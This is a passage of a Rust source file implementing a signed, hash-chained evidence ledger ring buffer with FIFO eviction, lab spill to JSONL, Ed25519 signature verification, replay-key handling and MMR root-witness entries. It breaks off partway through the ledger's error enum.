//! bd-2e73: Bounded evidence ledger ring buffer with lab spill-to-artifacts mode.
//!
//! Provides a fixed-capacity, allocation-stable container that retains the most
//! recent N entries in memory while maintaining deterministic FIFO overflow
//! semantics. In lab/test mode, a separate spill-to-artifacts path writes the
//! complete evidence stream to disk as JSONL.
//!
//! Supports Section 8.5 Invariant #3 (deterministic replay) and #9 (bounded
//! resource consumption).
//!
//! # Canonical Ordering Contract
//!
//! The ledger's canonical order is accepted append order, represented by the
//! monotonically increasing [`EntryId`] assigned during `append`. In-memory
//! retention, [`EvidenceLedger::iter_all`], [`EvidenceLedger::snapshot`], and
//! lab JSONL spill all preserve that order from oldest to newest among accepted
//! entries. Capacity eviction removes only the oldest retained prefix, so a
//! snapshot is always an ordered suffix of the accepted stream.
//!
//! Replay consumers must treat this append/`EntryId` order as authoritative for
//! ledger evidence. They must not reorder ledger entries by `decision_time`,
//! `timestamp_ms`, `trace_id`, `epoch_id`, JSON object order, or spill-file
//! offsets. Workflow replay has its own canonical order: `TraceStep.seq` must
//! be contiguous from zero, and replay iterates steps in that sequence order.
//! Batch evidence replay validators preserve the caller-supplied slice order;
//! callers that feed ledger snapshots should pass the snapshot entries as-is.
//!
//! # Invariants
//!
//! - INV-LEDGER-FIFO: overflow evicts the oldest entry (FIFO order)
//! - INV-LEDGER-BOUNDED: memory stays within configured max_entries and max_bytes
//! - INV-LEDGER-DETERMINISTIC: identical inputs produce identical snapshots
//! - INV-LEDGER-SEND-SYNC: SharedEvidenceLedger is Send + Sync
//!
//! Log codes:
//! - `EVD-LEDGER-001`: append success
//! - `EVD-LEDGER-002`: eviction (includes evicted entry_id)
//! - `EVD-LEDGER-003`: lab spill write
//! - `EVD-LEDGER-004`: capacity breach warning

use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::fmt;
use std::io::{BufWriter, Write};
use std::path::Path;
use std::sync::{
    Arc, RwLock,
    atomic::{AtomicBool, Ordering},
};

use crate::security::{
    constant_time,
    crypto::{Ed25519Verifier, SignatureVerifier},
};
use ed25519_dalek::{Signer, SigningKey, VerifyingKey};
use hex;
use sha2::{Digest, Sha256};
use std::convert::TryInto;

use crate::control_plane::mmr_proofs::{
    MmrRootWitnessReceipt, MmrRootWitnessTrustAnchor, MmrRootWitnessVerification,
    verify_root_witness_anteriority,
};

// ── Profiling instrumentation (bd-98xo5.12.4) ───────────────────────────
//
// Gated by `#[cfg(feature = "profiling")]` so production builds pay zero cost.
// Enable with `cargo build --features profiling` for perf measurement rounds.

#[cfg(feature = "profiling")]
use std::sync::{Mutex, OnceLock};
#[cfg(feature = "profiling")]
use std::time::Instant;

#[cfg(feature = "profiling")]
static EVIDENCE_LEDGER_APPEND_HISTOGRAM: OnceLock<Mutex<hdrhistogram::Histogram<u64>>> =
    OnceLock::new();

#[cfg(feature = "profiling")]
static EVIDENCE_LEDGER_APPEND_CALL_COUNT: std::sync::atomic::AtomicU64 =
    std::sync::atomic::AtomicU64::new(0);

#[cfg(feature = "profiling")]
const HISTOGRAM_FLUSH_INTERVAL: u64 = 10_000;

/// Sentinel frame for evidence_ledger::append — appears in flamegraphs as a
/// self-attributed bar for easy identification. Only compiled with profiling.
#[cfg(feature = "profiling")]
#[inline(never)]
fn _profile_evidence_ledger_append_sentinel() {
    std::hint::black_box(());
}

/// Record elapsed microseconds to the HDR histogram and flush summary
/// to tracing every HISTOGRAM_FLUSH_INTERVAL calls.
#[cfg(feature = "profiling")]
fn record_append_elapsed_us(elapsed_us: u64) {
    let histogram = EVIDENCE_LEDGER_APPEND_HISTOGRAM.get_or_init(|| {
        Mutex::new(
            hdrhistogram::Histogram::<u64>::new_with_bounds(1, 60_000_000, 3)
                .expect("HDR histogram bounds valid"),
        )
    });

    if let Ok(mut h) = histogram.lock() {
        let _ = h.record(elapsed_us);
    }

    let count = EVIDENCE_LEDGER_APPEND_CALL_COUNT
        .fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        .saturating_add(1);

    if count.is_multiple_of(HISTOGRAM_FLUSH_INTERVAL)
        && let Some(h) = EVIDENCE_LEDGER_APPEND_HISTOGRAM.get()
        && let Ok(h) = h.lock()
    {
        // Schema must match the T12.1 contract shipped in commit
        // 1c72a9f0 (canonical_serializer.rs:1028+): the perf-round
        // skill filters structured events by the `event_code` FIELD,
        // not by tracing target. Using `target:` (the original T12.4
        // emission shape) would have made these flushes invisible to
        // the consumer; the histogram still records but the round
        // summary would silently miss the evidence_ledger_append
        // surface. Schema parity with T12.1/T12.2/T12.3 also gives
        // cross-bead comparability across the four hot paths.
        let cumulative_us: u64 = h.iter_recorded().map(|v| v.value_iterated_to()).sum();
        tracing::info!(
            event_code = "perf.profile.span_summary",
            span_name = "evidence_ledger_append.us",
            cumulative_us,
            count,
            p50_us = h.value_at_quantile(0.50),
            p95_us = h.value_at_quantile(0.95),
            p99_us = h.value_at_quantile(0.99),
            max_us = h.max(),
            category = "CPU",
            evidence =
                "crates/franken-node/src/observability/evidence_ledger.rs::EvidenceLedger::append",
            "evidence_ledger_append perf span summary"
        );
    }
}

const MIN_SEEN_SIGNATURES: usize = 8192;
const ED25519_SIGNATURE_BYTES: usize = 64;
const SHA256_DIGEST_BYTES: usize = 32;
const CHAINED_EVIDENCE_SIGNATURE_PREFIX: &str = "chain-v1:";
const REPLAY_TIMESTAMP_BYTES: usize = 8;
const REPLAY_KEY_BYTES: usize = REPLAY_TIMESTAMP_BYTES + ED25519_SIGNATURE_BYTES;
const SPILL_FILE_BUFFER_BYTES: usize = 64 * 1024;
pub const MMR_ROOT_WITNESS_EVIDENCE_SCHEMA_VERSION: &str = "mmr-root-witness-evidence-v1";
pub const MMR_ROOT_WITNESS_EVIDENCE_DECISION_PREFIX: &str = "MMR-ROOT-WITNESS";
type ReplaySignature = [u8; ED25519_SIGNATURE_BYTES];
type ReplayKey = [u8; REPLAY_KEY_BYTES];
type EntryHash = [u8; SHA256_DIGEST_BYTES];

// ── Event codes ─────────────────────────────────────────────────────

pub mod event_codes {
    pub const LEDGER_APPEND: &str = "EVD-LEDGER-001";
    pub const LEDGER_EVICTION: &str = "EVD-LEDGER-002";
    pub const LEDGER_SPILL: &str = "EVD-LEDGER-003";
    pub const LEDGER_CAPACITY_WARN: &str = "EVD-LEDGER-004";
    pub const LEDGER_LOCK_POISON_RECOVERED: &str = "EVD-LEDGER-005";
    pub const LEDGER_CIRCUIT_BREAKER_OPEN: &str = "EVD-LEDGER-006";
    pub const LEDGER_CIRCUIT_BREAKER_CLOSED: &str = "EVD-LEDGER-007";
    pub const LEDGER_EMERGENCY_HALT: &str = "EVD-LEDGER-008";
}

// ── EntryId ─────────────────────────────────────────────────────────

/// Monotonically increasing entry identifier.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
pub struct EntryId(pub u64);

impl fmt::Display for EntryId {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "E-{:08}", self.0)
    }
}

// ── DecisionKind ────────────────────────────────────────────────────

/// Kinds of product control decisions.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DecisionKind {
    Admit,
    Deny,
    Quarantine,
    Release,
    Rollback,
    Throttle,
    Escalate,
}

impl DecisionKind {
    /// Return the stable lowercase label used in canonical entry encoding.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::DecisionKind;
    ///
    /// assert_eq!(DecisionKind::Quarantine.label(), "quarantine");
    /// ```
    pub fn label(&self) -> &'static str {
        match self {
            Self::Admit => "admit",
            Self::Deny => "deny",
            Self::Quarantine => "quarantine",
            Self::Release => "release",
            Self::Rollback => "rollback",
            Self::Throttle => "throttle",
            Self::Escalate => "escalate",
        }
    }
}

// ── EvidenceEntry ───────────────────────────────────────────────────

/// A single evidence entry in the ledger, matching the bd-nupr schema.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct EvidenceEntry {
    pub schema_version: String,
    pub entry_id: Option<String>,
    pub decision_id: String,
    pub decision_kind: DecisionKind,
    pub decision_time: String,
    pub timestamp_ms: u64,
    pub trace_id: String,
    pub epoch_id: u64,
    /// Serialized payload (opaque to the ledger).
    pub payload: serde_json::Value,
    /// Optional serialized size hint.
    /// The ledger derives its own budget accounting during append.
    #[serde(default)]
    pub size_bytes: usize,
    /// Ed25519 signature over the canonical entry representation. Legacy
    /// signatures are lowercase hex; `chain-v1:<hex>` also authenticates the
    /// predecessor. Required by ledgers constructed with a verifying key.
    #[serde(default)]
    pub signature: String,
    /// SHA-256 hash of the previous entry for hash chain integrity.
    /// Empty for the first entry in the ledger.
    #[serde(default)]
    pub prev_entry_hash: String,
}

impl EvidenceEntry {
    /// Estimate serialized byte size of this entry.
    ///
    /// # Examples
    ///
    /// ```rust
    /// use frankenengine_node::observability::evidence_ledger::test_entry;
    ///
    /// let entry = test_entry("DEC-001", 1);
    /// assert!(entry.estimated_size() > 0);
    /// ```
    pub fn estimated_size(&self) -> usize {
        serialized_json_size(self).unwrap_or(256)
    }
}

struct ByteCountingWriter {
    bytes_written: usize,
}

impl ByteCountingWriter {
    const fn new() -> Self {
        Self { bytes_written: 0 }
    }

    const fn bytes_written(&self) -> usize {
        self.bytes_written
    }
}

impl Write for ByteCountingWriter {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.bytes_written = self.bytes_written.saturating_add(buf.len());
        Ok(buf.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

struct CountingWrite<'a, W: Write + ?Sized> {
    inner: &'a mut W,
    bytes_written: usize,
}

impl<W: Write + ?Sized> CountingWrite<'_, W> {
    fn new(inner: &mut W) -> CountingWrite<'_, W> {
        CountingWrite {
            inner,
            bytes_written: 0,
        }
    }

    const fn bytes_written(&self) -> usize {
        self.bytes_written
    }
}

impl<W: Write + ?Sized> Write for CountingWrite<'_, W> {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        let written = self.inner.write(buf)?;
        self.bytes_written = self.bytes_written.saturating_add(written);
        Ok(written)
    }

    fn flush(&mut self) -> std::io::Result<()> {
        self.inner.flush()
    }
}

fn serialized_json_size<T>(value: &T) -> Result<usize, serde_json::Error>
where
    T: Serialize,
{
    let mut writer = ByteCountingWriter::new();
    serde_json::to_writer(&mut writer, value)?;
    Ok(writer.bytes_written())
}

fn serialized_json_bytes<T>(value: &T) -> Result<Vec<u8>, serde_json::Error>
where
    T: Serialize,
{
    serde_json::to_vec(value)
}

fn update_hash_json_bytes_len_prefixed(hasher: &mut Sha256, json_bytes: &[u8]) {
    let len = u64::try_from(json_bytes.len()).unwrap_or(u64::MAX);
    hasher.update(len.to_le_bytes());
    hasher.update(json_bytes);
}

#[cfg(test)]
fn update_hash_serialized_json_len_prefixed<T>(
    hasher: &mut Sha256,
    value: &T,
) -> Result<(), serde_json::Error>
where
    T: Serialize,
{
    let json_bytes = serialized_json_bytes(value)?;
    update_hash_json_bytes_len_prefixed(hasher, &json_bytes);
    Ok(())
}

fn replay_key(timestamp_ms: u64, signature: &ReplaySignature) -> ReplayKey {
    let mut replay_key = [0_u8; REPLAY_KEY_BYTES];
    replay_key[..REPLAY_TIMESTAMP_BYTES].copy_from_slice(&timestamp_ms.to_le_bytes());
    replay_key[REPLAY_TIMESTAMP_BYTES..].copy_from_slice(signature);
    replay_key
}

/// bd-17pb5: Compute hash of replay key for miss prefilter.
/// Uses domain separation to prevent collisions with other hash uses.
fn replay_key_hash(replay_key: &ReplayKey) -> u64 {
    let mut hasher = Sha256::new();
    hasher.update(b"evidence_ledger_replay_key_v1:");
    hasher.update(replay_key);
    let hash_bytes = hasher.finalize();
    // Use first 8 bytes as u64 hash value
    u64::from_le_bytes(hash_bytes[..8].try_into().unwrap())
}

fn replay_key_seen_in_slice_ct(replay_key: &ReplayKey, seen_replay_keys: &[ReplayKey]) -> bool {
    let mut found_match = false;
    for seen_replay_key in seen_replay_keys {
        found_match |= constant_time::ct_eq_bytes(replay_key, seen_replay_key);
    }
    found_match
}

fn entry_with_server_computed_size(mut normalized: EvidenceEntry) -> (EvidenceEntry, usize) {
    normalized.size_bytes = 0;
    let base_size = serialized_entry_size(&normalized);
    let size_without_size_digits = base_size.saturating_sub(1);

    // `size_bytes` is the only self-referential field in the serialized JSON, so
    // the fixed point is `n = base_without_digits + digits10(n)`.
    let mut digit_count = decimal_digit_count(base_size);
    let candidate_size = loop {
        let next_size = size_without_size_digits.saturating_add(digit_count);
        let next_digit_count = decimal_digit_count(next_size);
        if next_digit_count == digit_count {
            break next_size;
        }
        digit_count = next_digit_count;
    };

    normalized.size_bytes = candidate_size;
    (normalized, candidate_size)
}

fn entry_with_server_computed_size_with_payload_bytes(
    mut normalized: EvidenceEntry,
    payload_json_bytes: &[u8],
) -> (EvidenceEntry, usize) {
    normalized.size_bytes = 0;
    let base_size = serialized_entry_size_with_payload_bytes(&normalized, payload_json_bytes);
    let size_without_size_digits = base_size.saturating_sub(1);

    // `size_bytes` is the only self-referential field in the serialized JSON, so
    // the fixed point is `n = base_without_digits + digits10(n)`.
    let mut digit_count = decimal_digit_count(base_size);
    let candidate_size = loop {
        let next_size = size_without_size_digits.saturating_add(digit_count);
        let next_digit_count = decimal_digit_count(next_size);
        if next_digit_count == digit_count {
            break next_size;
        }
        digit_count = next_digit_count;
    };

    normalized.size_bytes = candidate_size;
    (normalized, candidate_size)
}

fn decimal_digit_count(value: usize) -> usize {
    let mut remaining = value;
    let mut digits: usize = 1;
    while remaining >= 10 {
        digits = digits.saturating_add(1);
        remaining /= 10;
    }
    digits
}

fn decimal_digit_count_u64(value: u64) -> usize {
    let mut remaining = value;
    let mut digits: usize = 1;
    while remaining >= 10 {
        digits = digits.saturating_add(1);
        remaining /= 10;
    }
    digits
}

fn json_string_size(value: &str) -> usize {
    let mut bytes = 2_usize;
    for character in value.chars() {
        bytes = bytes.saturating_add(match character {
            '"' | '\\' | '\u{08}' | '\u{0c}' | '\n' | '\r' | '\t' => 2,
            '\u{00}'..='\u{1f}' => 6,
            other => other.len_utf8(),
        });
    }
    bytes
}

fn json_field_size(field_name: &str, value_size: usize) -> usize {
    field_name
        .len()
        .saturating_add(3)
        .saturating_add(value_size)
}

fn add_json_field_size(
    total: &mut usize,
    field_count: &mut usize,
    field_name: &str,
    value_size: usize,
) {
    if *field_count > 0 {
        *total = (*total).saturating_add(1);
    }
    *field_count = (*field_count).saturating_add(1);
    *total = (*total).saturating_add(json_field_size(field_name, value_size));
}

fn serialized_entry_size(entry: &EvidenceEntry) -> usize {
    serialized_json_size(entry).unwrap_or(usize::MAX)
}

fn serialized_entry_size_with_payload_bytes(
    entry: &EvidenceEntry,
    payload_json_bytes: &[u8],
) -> usize {
    // Mirror serde_json's compact derived-struct layout without cloning the entry
    // or re-serializing the already materialized payload bytes.
    let mut size = 2_usize;
    let mut field_count = 0_usize;
    add_json_field_size(
        &mut size,
        &mut field_count,
        "schema_version",
        json_string_size(&entry.schema_version),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "entry_id",
        entry.entry_id.as_deref().map_or(4, json_string_size),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "decision_id",
        json_string_size(&entry.decision_id),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "decision_kind",
        json_string_size(entry.decision_kind.label()),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "decision_time",
        json_string_size(&entry.decision_time),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "timestamp_ms",
        decimal_digit_count_u64(entry.timestamp_ms),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "trace_id",
        json_string_size(&entry.trace_id),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "epoch_id",
        decimal_digit_count_u64(entry.epoch_id),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "payload",
        payload_json_bytes.len(),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "size_bytes",
        decimal_digit_count(entry.size_bytes),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "signature",
        json_string_size(&entry.signature),
    );
    add_json_field_size(
        &mut size,
        &mut field_count,
        "prev_entry_hash",
        json_string_size(&entry.prev_entry_hash),
    );
    size
}

/// Create a canonical representation of an EvidenceEntry for signature verification.
/// Excludes the signature and server-derived size fields to prevent circular dependency.
fn canonical_entry_bytes(entry: &EvidenceEntry) -> [u8; SHA256_DIGEST_BYTES] {
    let payload_json_bytes = serialized_json_bytes(&entry.payload).ok();
    canonical_entry_bytes_with_payload_bytes(entry, payload_json_bytes.as_deref())
}

fn canonical_entry_bytes_with_payload_bytes(
    entry: &EvidenceEntry,
    payload_json_bytes: Option<&[u8]>,
) -> [u8; SHA256_DIGEST_BYTES] {
    let mut hasher = Sha256::new();

    // Domain separator prevents attacks across different signing contexts
    hasher.update(b"evidence_ledger_entry_v1:");

    // Hash all fields except signature in deterministic order
    update_hash_len_prefixed(&mut hasher, entry.schema_version.as_bytes());
    match &entry.entry_id {
        Some(entry_id) => {
            hasher.update([1_u8]);
            update_hash_len_prefixed(&mut hasher, entry_id.as_bytes());
        }
        None => hasher.update([0_u8]),
    }
    update_hash_len_prefixed(&mut hasher, entry.decision_id.as_bytes());
    update_hash_len_prefixed(&mut hasher, entry.decision_kind.label().as_bytes());
    update_hash_len_prefixed(&mut hasher, entry.decision_time.as_bytes());
    hasher.update(entry.timestamp_ms.to_le_bytes());
    update_hash_len_prefixed(&mut hasher, entry.trace_id.as_bytes());
    hasher.update(entry.epoch_id.to_le_bytes());

    // Serialize payload deterministically without materializing a second temporary JSON buffer
    // when the caller already has the canonical payload bytes available.
    if let Some(payload_json_bytes) = payload_json_bytes {
        update_hash_json_bytes_len_prefixed(&mut hasher, payload_json_bytes);
    }

    hasher.finalize().into()
}

/// A separately versioned signature preimage commits to the already stable
/// entry digest and the exact predecessor chosen by the append transaction.
/// The predecessor belongs to an earlier entry, so this is not circular.
fn canonical_chained_entry_bytes_with_payload_bytes(
    entry: &EvidenceEntry,
    payload_json_bytes: Option<&[u8]>,
) -> [u8; SHA256_DIGEST_BYTES] {
    let mut hasher = Sha256::new();
    hasher.update(b"evidence_ledger_chained_entry_v1:");
    hasher.update(canonical_entry_bytes_with_payload_bytes(
        entry,
        payload_json_bytes,
    ));
    update_hash_len_prefixed(&mut hasher, entry.prev_entry_hash.as_bytes());
    hasher.finalize().into()
}

fn update_hash_len_prefixed(hasher: &mut Sha256, bytes: &[u8]) {
    let len = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
    hasher.update(len.to_le_bytes());
    hasher.update(bytes);
}

fn compute_entry_hash_bytes(entry: &EvidenceEntry) -> EntryHash {
    let payload_json_bytes = serialized_json_bytes(&entry.payload).ok();
    compute_entry_hash_bytes_with_payload_bytes(entry, payload_json_bytes.as_deref())
}

fn compute_entry_hash_bytes_with_payload_bytes(
    entry: &EvidenceEntry,
    payload_json_bytes: Option<&[u8]>,
) -> EntryHash {
    let mut hasher = Sha256::new();
    hasher.update(b"evidence_entry_v1:");
    hasher.update(
        u64::try_from(entry.schema_version.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(entry.schema_version.as_bytes());
    if let Some(entry_id) = &entry.entry_id {
        hasher.update([1]);
        hasher.update(
            u64::try_from(entry_id.len())
                .unwrap_or(u64::MAX)
                .to_le_bytes(),
        );
        hasher.update(entry_id.as_bytes());
    } else {
        hasher.update([0]);
    }
    hasher.update(
        u64::try_from(entry.decision_id.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(entry.decision_id.as_bytes());
    let decision_kind = entry.decision_kind.label();
    hasher.update(
        u64::try_from(decision_kind.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(decision_kind.as_bytes());
    hasher.update(
        u64::try_from(entry.decision_time.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(entry.decision_time.as_bytes());
    hasher.update(entry.timestamp_ms.to_le_bytes());
    hasher.update(
        u64::try_from(entry.trace_id.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(entry.trace_id.as_bytes());
    hasher.update(entry.epoch_id.to_le_bytes());

    // Hash the serialized payload for deterministic content representation.
    // Reuse pre-serialized payload bytes when available to avoid duplicate payload serialization
    // on the signed append hot path.
    if let Some(payload_json_bytes) = payload_json_bytes {
        update_hash_json_bytes_len_prefixed(&mut hasher, payload_json_bytes);
    } else {
        hasher.update(0_u64.to_le_bytes());
    }

    hasher.update(entry.size_bytes.to_le_bytes());
    hasher.update(
        u64::try_from(entry.signature.len())
            .unwrap_or(u64::MAX)
            .to_le_bytes(),
    );
    hasher.update(entry.signature.as_bytes());

    // NOTE: prev_entry_hash is intentionally excluded to prevent circular dependency
    hasher.finalize().into()
}

fn encode_entry_hash(hash: &EntryHash) -> String {
    hex::encode(hash)
}

/// Return the stable hash-chain digest for an evidence entry as lowercase hex.
pub fn evidence_entry_hash_hex(entry: &EvidenceEntry) -> String {
    encode_entry_hash(&compute_entry_hash_bytes(entry))
}

/// Sign an evidence entry using an Ed25519 signing key.
///
/// # Examples
///
/// ```rust
/// use ed25519_dalek::SigningKey;
/// use frankenengine_node::observability::evidence_ledger::{sign_evidence_entry, test_entry};
///
/// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
/// let mut entry = test_entry("DEC-001", 1);
/// sign_evidence_entry(&mut entry, &signing_key);
///
/// assert!(!entry.signature.is_empty());
/// ```
pub fn sign_evidence_entry(entry: &mut EvidenceEntry, signing_key: &SigningKey) {
    let canonical_bytes = canonical_entry_bytes(entry);
    let signature_bytes = signing_key.sign(&canonical_bytes).to_bytes();
    entry.signature = hex::encode(signature_bytes);
}

/// Sign an entry and its exact predecessor using the `chain-v1` contract.
///
/// The caller must assign `prev_entry_hash` before signing. The durable ledger
/// does this inside its append transaction. Unlike the legacy standalone
/// signature, a chained signature becomes invalid if a retained row is relinked
/// to hide a deleted predecessor. The existing entry hash already includes the
/// signature, so it commits to this authenticated linkage without changing the
/// frozen legacy hash representation.
pub fn sign_chained_evidence_entry(entry: &mut EvidenceEntry, signing_key: &SigningKey) {
    let payload_json_bytes = serialized_json_bytes(&entry.payload).ok();
    let canonical_bytes =
        canonical_chained_entry_bytes_with_payload_bytes(entry, payload_json_bytes.as_deref());
    let signature_bytes = signing_key.sign(&canonical_bytes).to_bytes();
    entry.signature = format!(
        "{CHAINED_EVIDENCE_SIGNATURE_PREFIX}{}",
        hex::encode(signature_bytes)
    );
}

/// Whether the entry carries the supported chained-signature format.
///
/// This checks the exact version tag and canonical encoding only. It does not
/// authenticate the entry; callers must also use [`verify_evidence_entry`] with
/// their trusted key and validate the predecessor against the retained chain.
#[must_use]
pub fn evidence_entry_has_chained_signature(entry: &EvidenceEntry) -> bool {
    entry
        .signature
        .strip_prefix(CHAINED_EVIDENCE_SIGNATURE_PREFIX)
        .is_some_and(|signature| {
            signature.len() == ED25519_SIGNATURE_BYTES * 2 && is_canonical_lower_hex(signature)
        })
}

/// Verify the signature on an evidence entry using an Ed25519 verifying key.
/// Both legacy standalone signatures and predecessor-bound `chain-v1`
/// signatures are supported. A failed chained verification never retries the
/// legacy signature domain.
///
/// # Examples
///
/// ```rust
/// use ed25519_dalek::SigningKey;
/// use frankenengine_node::observability::evidence_ledger::{
///     sign_evidence_entry, test_entry, verify_evidence_entry,
/// };
///
/// let signing_key = SigningKey::from_bytes(&[7_u8; 32]);
/// let mut entry = test_entry("DEC-001", 1);
/// sign_evidence_entry(&mut entry, &signing_key);
///
/// verify_evidence_entry(&entry, &signing_key.verifying_key()).unwrap();
/// ```
pub fn verify_evidence_entry(
    entry: &EvidenceEntry,
    verifying_key: &VerifyingKey,
) -> Result<(), LedgerError> {
    verify_evidence_entry_bytes(entry, verifying_key).map(|_| ())
}

/// Build a ledger entry that records an independently witnessed MMR root.
///
/// The receipt is verified against `as_of_unix_seconds` before the entry is
/// produced, so appending this entry records proof that the root was observed
/// no later than the supplied cutoff.
pub fn mmr_root_witness_evidence_entry(
    receipt: &MmrRootWitnessReceipt,
    anchor: &MmrRootWitnessTrustAnchor,
    as_of_unix_seconds: u64,
) -> Result<EvidenceEntry, LedgerError> {
    build_mmr_root_witness_evidence_entry(receipt, anchor, as_of_unix_seconds)
        .map(|(entry, _)| entry)
}

fn build_mmr_root_witness_evidence_entry(
    receipt: &MmrRootWitnessReceipt,
    anchor: &MmrRootWitnessTrustAnchor,
    as_of_unix_seconds: u64,
) -> Result<(EvidenceEntry, MmrRootWitnessVerification), LedgerError> {
    // bd-7fubt: the anchor must come from the caller. Appending this entry
    // records a claim that the root was observed no later than the cutoff, so
    // verifying against the receipt's own embedded signer set would let a forged
    // receipt write its own proof-of-anteriority into the ledger.
    let verification = verify_root_witness_anteriority(receipt, anchor, as_of_unix_seconds)
        .map_err(|source| LedgerError::InvalidEvidence {
            reason: format!("root witness proof invalid: {source}"),
        })?;
    let timestamp_ms = receipt
        .statement
        .observed_at_unix_seconds
        .checked_mul(1000)
        .ok_or_else(|| LedgerError::InvalidEvidence {
            reason: "root witness observed_at_unix_seconds overflows milliseconds".to_string(),
        })?;
    let root_hash_prefix =
        receipt
            .statement
            .root
            .root_hash
            .get(..16)
            .ok_or_else(|| LedgerError::InvalidEvidence {
                reason: "root witness root_hash is shorter than 16 bytes".to_string(),
            })?;
    let root_hash_prefix_hex = hex::encode(root_hash_prefix);
    let payload = serde_json::json!({
        "schema_version": MMR_ROOT_WITNESS_EVIDENCE_SCHEMA_VERSION,
        "as_of_unix_seconds": as_of_unix_seconds,
        "receipt": receipt,
        "verification": verification,
    });

    Ok((
        EvidenceEntry {
            schema_version: MMR_ROOT_WITNESS_EVIDENCE_SCHEMA_VERSION.to_string(),
            entry_id: None,
            decision_id: format!(
                "{MMR_ROOT_WITNESS_EVIDENCE_DECISION_PREFIX}-{root_hash_prefix_hex}"
            ),
            decision_kind: DecisionKind::Admit,
            decision_time: receipt.timestamp.clone(),
            timestamp_ms,
            trace_id: receipt.trace_id.clone(),
            epoch_id: receipt.statement.root.tree_size,
            payload,
            size_bytes: 0,
            signature: String::new(),
            prev_entry_hash: String::new(),
        },
        verification,
    ))
}

fn verify_evidence_entry_bytes(
    entry: &EvidenceEntry,
    verifying_key: &VerifyingKey,
) -> Result<ReplaySignature, LedgerError> {
    let payload_json_bytes = serialized_json_bytes(&entry.payload).ok();
    verify_evidence_entry_bytes_with_payload_bytes(
        entry,
        verifying_key,
        payload_json_bytes.as_deref(),
    )
}

fn verify_evidence_entry_bytes_with_payload_bytes(
    entry: &EvidenceEntry,
    verifying_key: &VerifyingKey,
    payload_json_bytes: Option<&[u8]>,
) -> Result<ReplaySignature, LedgerError> {
    let (canonical_bytes, encoded_signature) = match entry
        .signature
        .strip_prefix(CHAINED_EVIDENCE_SIGNATURE_PREFIX)
    {
        Some(signature) => (
            canonical_chained_entry_bytes_with_payload_bytes(entry, payload_json_bytes),
            signature,
        ),
        None => (
            canonical_entry_bytes_with_payload_bytes(entry, payload_json_bytes),
            entry.signature.as_str(),
        ),
    };
    let signature_bytes = decode_replay_signature(encoded_signature)?;

    // Use trait-based verification for better abstraction
    let verifier = Ed25519Verifier::new(*verifying_key);
    verifier
        .verify(&canonical_bytes, &signature_bytes)
        .map_err(|_| LedgerError::SignatureInvalid {
            reason: "signature verification failed: ManifestSignatureInvalid".to_string(),
        })?;

    Ok(signature_bytes)
}

fn decode_replay_signature(signature: &str) -> Result<ReplaySignature, LedgerError> {
    // SECURITY: Cap signature hex length to prevent memory DoS attacks
    // Ed25519 signatures are 64 bytes = 128 hex chars. Allow up to 256 hex chars (128 raw bytes).
    if signature.len() > 256 {
        return Err(LedgerError::SignatureInvalid {
            reason: format!(
                "signature hex too long: {} chars (max 256)",
                signature.len()
            ),
        });
    }

    if signature.is_empty() {
        return Err(LedgerError::SignatureInvalid {
            reason: "signature cannot be empty".to_string(),
        });
    }

    if !is_canonical_lower_hex(signature) {
        return Err(LedgerError::SignatureInvalid {
            reason: "signature must use canonical lowercase hex".to_string(),
        });
    }

    if signature.len() == ED25519_SIGNATURE_BYTES * 2 {
        let mut signature_bytes = [0_u8; ED25519_SIGNATURE_BYTES];
        hex::decode_to_slice(signature, &mut signature_bytes).map_err(|e| {
            LedgerError::SignatureInvalid {
                reason: format!("invalid hex signature: {}", e),
            }
        })?;
        return Ok(signature_bytes);
    }

    let signature_bytes = hex::decode(signature).map_err(|e| LedgerError::SignatureInvalid {
        reason: format!("invalid hex signature: {}", e),
    })?;

    signature_bytes
        .as_slice()
        .try_into()
        .map_err(|_| LedgerError::SignatureInvalid {
            reason: format!(
                "signature must decode to exactly {} bytes (got {})",
                ED25519_SIGNATURE_BYTES,
                signature_bytes.len()
            ),
        })
}

fn is_canonical_lower_hex(value: &str) -> bool {
    !value.is_empty()
        && value
            .bytes()
            .all(|byte| matches!(byte, b'0'..=b'9' | b'a'..=b'f'))
}

// ── LedgerError ─────────────────────────────────────────────────────

/// Errors from ledger operations.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum LedgerError {
    /// The ledger is configured with zero entry capacity.
    ZeroEntryCapacity,
    /// A single entry exceeds the max_bytes budget.
    EntryTooLarge { entry_size: usize, max_bytes: usize },
    /// Spill write failed.
    SpillError { reason: String },
    /// Entry signature verification failed - prevents injection attacks.
    SignatureInvalid { reason: String },
    /// Replay attack detected - timestamp+signature combination already seen.
    ReplayAttack {
        timestamp_ms: u64,
        signature: String,
    },
    /// Hash chain validation failed - entry's prev_entry_hash doesn't match ledger state.
    HashChainBroken {
